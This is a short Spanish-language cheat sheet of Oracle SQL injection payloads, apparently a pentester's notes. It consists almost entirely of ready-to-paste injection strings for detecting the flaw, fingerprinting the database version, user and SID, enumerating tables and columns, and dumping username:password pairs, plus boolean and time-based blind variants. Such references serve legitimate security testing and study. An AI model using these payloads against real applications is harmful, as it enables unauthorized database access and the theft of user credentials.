tags:
  - sqli
  - oracle
  - database
  - injection

# Oracle SQL Injection

> ⚠️ Oracle NO permite stacked queries. Siempre usar UNION.
> Siempre incluir `FROM dual` en las consultas.

## Detección

| Comilla simple | `'` |
| NULL test | `' AND 1=1-- ` |
| Time-based | `' AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- ` |
| FROM dual | `' UNION SELECT NULL FROM dual-- ` |

## Versión y motor

| Banner | `' UNION SELECT NULL,banner,NULL FROM v$version WHERE ROWNUM=1-- ` |
| Versión | `' UNION SELECT NULL,version,NULL FROM v$instance-- ` |
| Usuario | `' UNION SELECT NULL,USER,NULL FROM dual-- ` |
| SID | `' UNION SELECT NULL,instance_name,NULL FROM v$instance-- ` |

## Enumeración de tablas

| Tablas del usuario | `' UNION SELECT NULL,LISTAGG(table_name,',') WITHIN GROUP(ORDER BY table_name),NULL FROM user_tables-- ` |
| Todas las tablas | `' UNION SELECT NULL,table_name,NULL FROM all_tables WHERE ROWNUM<=20-- ` |

## Enumeración de columnas

| Columnas | `' UNION SELECT NULL,LISTAGG(column_name,',') WITHIN GROUP(ORDER BY column_name),NULL FROM user_tab_columns WHERE table_name='TABLE_NAME'-- ` |

## Extracción de datos

| Básico | `' UNION SELECT NULL,username||':'||password,NULL FROM users-- ` |
| Con LISTAGG | `' UNION SELECT NULL,LISTAGG(username||':'||password,',') WITHIN GROUP(ORDER BY username),NULL FROM users-- ` |

## Blind

| Boolean | `' AND SUBSTR(USER,1,1)='A'-- ` |
| Time-based | `' AND 1=(CASE WHEN SUBSTR(USER,1,1)='A' THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 1 END)-- ` |
